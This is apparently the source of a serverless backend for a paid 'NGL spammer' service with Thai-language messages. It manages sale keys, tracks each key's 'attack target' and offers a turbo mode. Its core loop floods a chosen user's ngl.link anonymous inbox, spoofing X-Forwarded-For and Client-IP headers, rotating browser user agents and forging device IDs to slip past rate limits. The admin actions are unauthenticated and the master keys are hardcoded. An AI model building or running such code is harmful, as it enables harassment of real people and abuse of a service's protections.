// api/submit.js - 3007X on top Backend (Vercel Serverless REST API)

const FIREBASE_DB_URL = process.env.FIREBASE_DB_URL || "https://shop-25ffb-default-rtdb.asia-southeast1.firebasedatabase.app";
const PERMANENT_KEYS = new Set(['admin', 'mhon', 'Poom']);
const ADMIN_KEYS = new Set(['admin', 'mhon']);

async function getFirebaseKeys() {
    try {
        const res = await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys.json`);
        return (await res.json()) || {};
    } catch (e) {
        return {};
    }
}

async function getSingleKey(key) {
    try {
        const res = await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys/${encodeURIComponent(key)}.json`);
        return await res.json();
    } catch (e) {
        return null;
    }
}

async function updateSingleKeyField(key, fields) {
    await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys/${encodeURIComponent(key)}.json`, {
        method: 'PATCH',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(fields)
    });
}

async function setSingleKey(key, data) {
    await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys/${encodeURIComponent(key)}.json`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data)
    });
}

async function deleteSingleKey(key) {
    await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys/${encodeURIComponent(key)}.json`, {
        method: 'DELETE'
    });
}

async function getGlobalCounter() {
    try {
        const res = await fetch(`${FIREBASE_DB_URL}/ngl_global_counter.json`);
        return (await res.json()) || 0;
    } catch (e) {
        return 0;
    }
}

async function increaseGlobalCounter(amount = 1) {
    try {
        const cur = await getGlobalCounter();
        await fetch(`${FIREBASE_DB_URL}/ngl_global_counter.json`, {
            method: 'PUT',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(cur + amount)
        });
    } catch (e) {}
}

async function getMaintenanceStatus() {
    try {
        const res = await fetch(`${FIREBASE_DB_URL}/ngl_global_shutdown.json`);
        const val = await res.json();
        return val === true || val === "true";
    } catch (e) {
        return false;
    }
}

function isKeyExpired(keyData) {
    if (!keyData || !keyData.expiresAt) return false;
    const exp = Date.parse(keyData.expiresAt);
    if (Number.isNaN(exp)) return false;
    return Date.now() > exp;
}

function generateAdvancedIP() {
    const pools = [
        [49, 228, 0, 255], [171, 96, 0, 254], [182, 52, 0, 254], [124, 120, 0, 254], [180, 180, 0, 255]
    ];
    const base = pools[Math.floor(Math.random() * pools.length)];
    return `${base[0]}.${base[1]}.${Math.floor(Math.random() * (base[3] - base[2] + 1)) + base[2]}.${Math.floor(Math.random() * 254) + 1}`;
}

export default async function handler(req, res) {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    if (req.method === 'OPTIONS') return res.status(200).end();
    if (req.method !== 'POST') return res.status(405).json({ error: 'Method Not Allowed' });

    try {
        const {
            action, username, question, key, targetKey,
            requestedMode, isFirstPacket, shutdownStatus,
            isSpeedAllowed, maxCount, expiresAt, note, isAdmin
        } = req.body || {};

        const isSystemShutdownActive = await getMaintenanceStatus();

        // เช็กสถานะปิดปรับปรุง
        if (action === 'check_maintenance') {
            if (PERMANENT_KEYS.has(key)) {
                return res.status(200).json({ isShutdown: false, bypass: true });
            }
            return res.status(200).json({ isShutdown: isSystemShutdownActive });
        }

        // ตรวจสอบคีย์ก่อนเข้าเว็บ
        if (action === 'verify_key') {
            const cleanKey = (key || '').trim();
            if (!cleanKey) {
                return res.status(400).json({ success: false, error: 'กรุณาใส่คีย์ก่อนเข้าใช้งาน' });
            }
            if (PERMANENT_KEYS.has(cleanKey)) {
                return res.status(200).json({
                    success: true,
                    key: cleanKey,
                    isAdmin: ADMIN_KEYS.has(cleanKey),
                    isSpeedAllowed: true,
                    maxCount: 0,
                    usedCount: 0,
                    expiresAt: null
                });
            }
            if (isSystemShutdownActive) {
                return res.status(200).json({ success: false, isSystemOffline: true, error: 'ระบบปิดปรับปรุงชั่วคราว' });
            }
            const keyData = await getSingleKey(cleanKey);
            if (!keyData) {
                return res.status(403).json({ success: false, error: 'คีย์ไม่ถูกต้องหรือไม่มีในระบบ' });
            }
            if (keyData.forceStopRequested === true || keyData.forceStopRequested === "true") {
                return res.status(403).json({ success: false, error: 'คีย์นี้ถูกระงับการใช้งาน' });
            }
            if (isKeyExpired(keyData)) {
                return res.status(403).json({ success: false, error: 'คีย์นี้หมดอายุแล้ว' });
            }
            return res.status(200).json({
                success: true,
                key: cleanKey,
                isAdmin: keyData.isAdmin === true,
                isSpeedAllowed: keyData.isSpeedAllowed === true,
                maxCount: Number(keyData.maxCount || 0),
                usedCount: Number(keyData.usedCount || 0),
                expiresAt: keyData.expiresAt || null
            });
        }

        // ==========================================
        // แผงควบคุมแอดมิน (ADMIN ZONE)
        // ==========================================
        if (action === 'admin_get_keys') {
            const [allowedKeys, globalCount] = await Promise.all([getFirebaseKeys(), getGlobalCounter()]);
            return res.status(200).json({
                success: true,
                keys: allowedKeys,
                globalCounter: globalCount,
                isSystemShutdown: isSystemShutdownActive
            });
        }

        if (action === 'admin_global_shutdown') {
            await fetch(`${FIREBASE_DB_URL}/ngl_global_shutdown.json`, {
                method: 'PUT',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(shutdownStatus === 'true' || shutdownStatus === true)
            });
            return res.status(200).json({
                success: true,
                message: (shutdownStatus === 'true' || shutdownStatus === true) ? 'ปิดระบบหน้าเว็บแล้ว' : 'เปิดระบบหน้าเว็บแล้ว'
            });
        }

        if (action === 'admin_add_key') {
            const cleanTarget = (targetKey || '').trim();
            if (!cleanTarget) return res.status(400).json({ error: 'กรุณาระบุชื่อคีย์' });
            const existing = await getSingleKey(cleanTarget);
            if (existing) return res.status(409).json({ error: `มีคีย์ "${cleanTarget}" อยู่ในระบบแล้ว` });

            await setSingleKey(cleanTarget, {
                usedBy: "none",
                isSpeedAllowed: Boolean(isSpeedAllowed),
                isAdmin: Boolean(isAdmin),
                maxCount: Number(maxCount) > 0 ? Number(maxCount) : 0,
                usedCount: 0,
                expiresAt: expiresAt || null,
                note: (note || '').trim(),
                createdAt: new Date().toISOString(),
                isBlasting: false,
                currentAttackTarget: "-",
                lastMessageSent: "-",
                lastActiveTime: "-",
                forceStopRequested: false
            });
            return res.status(200).json({ success: true, message: `เพิ่มคีย์ "${cleanTarget}" เรียบร้อย` });
        }

        if (action === 'admin_update_key') {
            const cleanTarget = (targetKey || '').trim();
            if (!cleanTarget) return res.status(400).json({ error: 'กรุณาระบุชื่อคีย์' });
            const existing = await getSingleKey(cleanTarget);
            if (!existing) return res.status(404).json({ error: 'ไม่พบคีย์นี้ในระบบ' });

            const updates = {};
            if (typeof isSpeedAllowed === 'boolean') updates.isSpeedAllowed = isSpeedAllowed;
            if (typeof isAdmin === 'boolean') updates.isAdmin = isAdmin;
            if (maxCount !== undefined) updates.maxCount = Number(maxCount) > 0 ? Number(maxCount) : 0;
            if (expiresAt !== undefined) updates.expiresAt = expiresAt || null;
            if (note !== undefined) updates.note = String(note).trim();

            await updateSingleKeyField(cleanTarget, updates);
            return res.status(200).json({ success: true, message: `อัปเดตคีย์ "${cleanTarget}" แล้ว` });
        }

        if (action === 'admin_toggle_speed') {
            const existing = await getSingleKey(targetKey);
            if (!existing) return res.status(404).json({ error: 'ไม่พบคีย์นี้ในระบบ' });
            const nextVal = !existing.isSpeedAllowed;
            await updateSingleKeyField(targetKey, { isSpeedAllowed: nextVal });
            return res.status(200).json({
                success: true,
                message: `ตั้งค่าเทอร์โบ "${targetKey}" เป็น ${nextVal ? 'เปิด' : 'ปิด'}`
            });
        }

        if (action === 'admin_force_stop') {
            const existing = await getSingleKey(targetKey);
            if (!existing) return res.status(404).json({ error: 'ไม่พบคีย์นี้ในระบบ' });
            await updateSingleKeyField(targetKey, {
                forceStopRequested: true,
                isBlasting: false,
                currentAttackTarget: "ถูกระงับโดยแอดมิน"
            });
            return res.status(200).json({ success: true, message: `ระงับคีย์ "${targetKey}" แล้ว` });
        }

        if (action === 'admin_unblock_key') {
            const existing = await getSingleKey(targetKey);
            if (!existing) return res.status(404).json({ error: 'ไม่พบคีย์นี้ในระบบ' });
            await updateSingleKeyField(targetKey, {
                forceStopRequested: false,
                isBlasting: false,
                currentAttackTarget: "-"
            });
            return res.status(200).json({ success: true, message: `ปลดล็อกคีย์ "${targetKey}" แล้ว` });
        }

        if (action === 'admin_reset_key') {
            const existing = await getSingleKey(targetKey);
            if (!existing) return res.status(404).json({ error: 'ไม่พบคีย์นี้ในระบบ' });
            await updateSingleKeyField(targetKey, {
                usedCount: 0,
                isBlasting: false,
                forceStopRequested: false,
                currentAttackTarget: "-",
                lastMessageSent: "-",
                lastActiveTime: "-"
            });
            return res.status(200).json({ success: true, message: `รีเซ็ตข้อมูลคีย์ "${targetKey}" แล้ว` });
        }

        if (action === 'admin_delete_key') {
            await deleteSingleKey(targetKey);
            return res.status(200).json({ success: true, message: `ลบคีย์ "${targetKey}" แล้ว` });
        }

        if (action === 'client_finish') {
            const existing = await getSingleKey(key);
            if (existing) {
                await updateSingleKeyField(key, { isBlasting: false, currentAttackTarget: "-" });
            }
            return res.status(200).json({ success: true });
        }

        // ==========================================
        // ตรวจสอบสิทธิ์ก่อนส่งข้อความ
        // ==========================================
        const isPermanentKey = PERMANENT_KEYS.has(key);

        if (isSystemShutdownActive && !isPermanentKey) {
            return res.status(200).json({ isSystemOffline: true, error: 'ระบบปิดปรับปรุงชั่วคราว' });
        }

        const keyData = isPermanentKey ? null : await getSingleKey(key);
        if (!isPermanentKey) {
            if (!keyData) return res.status(403).json({ error: 'คีย์ไม่ถูกต้อง' });
            if (keyData.forceStopRequested === true || keyData.forceStopRequested === "true") {
                return res.status(200).json({ forceStopped: true, error: 'คีย์นี้ถูกระงับโดยแอดมิน' });
            }
            if (isKeyExpired(keyData)) {
                return res.status(403).json({ error: 'คีย์หมดอายุแล้ว' });
            }
            if (keyData.maxCount > 0 && (keyData.usedCount || 0) >= keyData.maxCount) {
                return res.status(403).json({ error: 'คีย์นี้ใช้ครบจำนวนโควตาแล้ว' });
            }
            if (requestedMode === 'cyber' && !keyData.isSpeedAllowed) {
                return res.status(403).json({ error: 'คีย์นี้ไม่มีสิทธิ์ใช้โหมดความเร็วสูง' });
            }
        }

        const cleanUsername = (username || '').trim().replace('https://ngl.link/', '');
        const timeString = new Date().toLocaleTimeString('th-TH', { timeZone: 'Asia/Bangkok' });

        if (!isPermanentKey && (isFirstPacket || keyData.currentAttackTarget !== cleanUsername)) {
            await updateSingleKeyField(key, {
                isBlasting: true,
                currentAttackTarget: cleanUsername,
                lastMessageSent: question || '',
                lastActiveTime: timeString,
                forceStopRequested: false
            });
        }

        const browserPool = [
            { ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/604.1', plat: '"iOS"', brand: '"Safari";v="18"' },
            { ua: 'Mozilla/5.0 (Linux; Android 15; SM-S938B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Mobile Safari/537.36', plat: '"Android"', brand: '"Google Chrome";v="140"' },
            { ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36', plat: '"Windows"', brand: '"Google Chrome";v="141"' }
        ];

        const sendPacketWithRetry = async () => {
            let attempt = 0;
            while (attempt < 2) {
                try {
                    const spoofedIP = generateAdvancedIP();
                    const browser = browserPool[Math.floor(Math.random() * browserPool.length)];
                    const fakeBoundaryId = 'MCH_SPOOF_' + Math.random().toString(36).substring(2, 10).toUpperCase();
                    const rawBody = `username=${encodeURIComponent(cleanUsername)}&question=${encodeURIComponent(question || '')}&deviceId=${encodeURIComponent(fakeBoundaryId)}&gameSlug=&referrer=`;

                    const response = await fetch('https://ngl.link/api/submit', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'user-agent': browser.ua,
                            'referer': `https://ngl.link/${encodeURIComponent(cleanUsername)}`,
                            'X-Forwarded-For': spoofedIP,
                            'Client-IP': spoofedIP,
                            'sec-ch-ua-platform': browser.plat,
                            'sec-ch-ua': `${browser.brand}, "Not=A?Brand";v="99"`,
                            'X-Requested-With': 'XMLHttpRequest'
                        },
                        body: rawBody,
                        signal: AbortSignal.timeout(3500)
                    });

                    if (response.ok) return true;
                } catch (e) {}
                attempt++;
            }
            return false;
        };

        // โหมดเทอร์โบ: ยิงครั้งละ 1 ข้อความ (ไม่ใช่ burst) แต่ฝั่ง client จะเว้นระยะห่างสั้นลงเป็น 1/3
        if (requestedMode === 'cyber') {
            const successCyber = await sendPacketWithRetry();
            if (successCyber) {
                await increaseGlobalCounter(1);
                if (!isPermanentKey) {
                    await updateSingleKeyField(key, { usedCount: (keyData.usedCount || 0) + 1 });
                }
                return res.status(200).json({ success: true, mode: 'cyber_fast_single' });
            }
            return res.status(429).json({ error: 'ส่งถี่เกินไป ลองลดความเร็วลง' });
        }

        const successNormal = await sendPacketWithRetry();
        if (successNormal) {
            await increaseGlobalCounter(1);
            if (!isPermanentKey) {
                await updateSingleKeyField(key, { usedCount: (keyData.usedCount || 0) + 1 });
            }
            return res.status(200).json({ success: true });
        }
        return res.status(429).json({ error: 'ส่งถี่เกินไป ลองลดความเร็วลง' });

    } catch (error) {
        return res.status(500).json({ error: 'เกิดข้อผิดพลาดฝั่งเซิร์ฟเวอร์' });
    }
}
